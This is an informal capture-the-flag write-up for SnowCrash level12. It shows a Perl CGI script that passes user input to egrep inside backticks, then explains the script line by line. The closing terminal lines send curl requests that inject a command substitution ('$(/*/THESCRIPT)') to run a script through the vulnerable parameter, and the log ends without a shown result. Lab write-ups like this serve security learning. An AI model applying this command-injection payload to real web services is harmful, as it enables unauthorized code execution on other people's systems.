Level12 gives us a perl script. We should probably try something similar and injecting the `getflag` command.

```perl
#!/usr/bin/env perl
# localhost:4646
use CGI qw{param};
print "Content-type: text/html\n\n";

sub t {
  $nn = $_[1];
  $xx = $_[0];
  $xx =~ tr/a-z/A-Z/;
  $xx =~ s/\s.*//;
  @output = `egrep "^$xx" /tmp/xd 2>&1`;
  foreach $line (@output) {
      ($f, $s) = split(/:/, $line);
      if($s =~ $nn) {
          return 1;
      }
  }
  return 0;
}

sub n {
  if($_[0] == 1) {
      print("..");
  } else {
      print(".");
  }
}

n(t(param("x"), param("y")));
```

But shit it looks awful and partially (if not completly) obfuscated

We'll try to manually de-obfuscate it

```perl
#!/usr/bin/env perl
# localhost:4646
use CGI qw{param};
print "Content-type: text/html\n\n";

sub func2 {
  $y_param = $_[1]; #param y
  $x_param = $_[0]; #param x
  $x_param =~ tr/a-z/A-Z/; # to_upper to param x
  $x_param =~ s/\s.*//; # rm everything after the first whitespace (included)
  @output = `egrep "^$x_param" /tmp/xd 2>&1`; #look for lines in /tmp/xd that starts with x_param, and store them in output
  foreach $line (@output) {
      ($f, $s) = split(/:/, $line);
      if($s =~ $y_param) {
          return 1;
      }
  }
  return 0;
}

sub func1 {
  if($_[0] == 1) { #if return of func2 = 1
      print("..");
  } else {
      print(".");
  }
}

func1(func2(param("x"), param("y")));
```

level12@SnowCrash:~$ echo "${echo a }^C
level12@SnowCrash:~$ curl localhost:4646?x='$(/*/THESCRIPT)'
..level12@SnowCrash:~$ curl localhost:4646?x='$(/*/THESCRIPT)'
level12@SnowCrash:~$
